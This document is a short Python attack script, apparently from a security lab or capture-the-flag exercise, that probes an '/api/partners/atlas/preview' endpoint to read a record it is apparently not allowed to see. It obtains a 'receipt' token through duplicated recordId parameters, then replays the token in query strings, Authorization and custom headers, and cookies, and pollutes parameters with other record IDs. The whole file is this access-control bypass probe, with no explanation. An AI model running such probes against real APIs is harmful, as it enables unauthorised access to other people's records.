from lib import *
s=sess()
r=req(s,'GET','/api/partners/atlas/preview?recordId=rec-104&recordId=rec-eclipse-772'); print(r.text)
t=r.json()['receipt']
P='/api/partners/atlas/preview'
tests=[
 (P+'?recordId=rec-eclipse-772&receipt='+t,{}),
 (P+'?recordId=rec-104&recordId=rec-eclipse-772&receipt='+t,{}),
 (P+'?recordId=rec-eclipse-772',{'X-Receipt':t}),
 (P+'?recordId=rec-eclipse-772',{'Authorization':'Bearer '+t}),
 (P+'?receipt='+t,{}),
 (P+'?recordId=rec-104&receipt='+t,{}),
 (P+'?recordId=rec-eclipse-772',{'Cookie':'eclipse_session='+s.cookies['eclipse_session']+'; receipt='+t}),
 (P+'?recordId=rec-104&recordId=rec-eclipse-772&recordId=rec-eclipse-772',{}),
 (P+'?recordId=rec-104&recordId=DOC-4301',{}),
 (P+'?recordId=rec-104&recordId=rec-112',{}),
 (P+'?recordId=rec-104&recordId=WF-2407',{}),
 (P+'?recordId=rec-104&recordId=TR-9081',{}),
 (P+'?recordId=rec-eclipse-772',{}),
 (P+'?recordId=',{}),
 (P,{}),
]
for u,h in tests:
    r=req(s,'GET',u,headers=h); print(r.status_code,u[:90],h.keys(),r.text[:300])
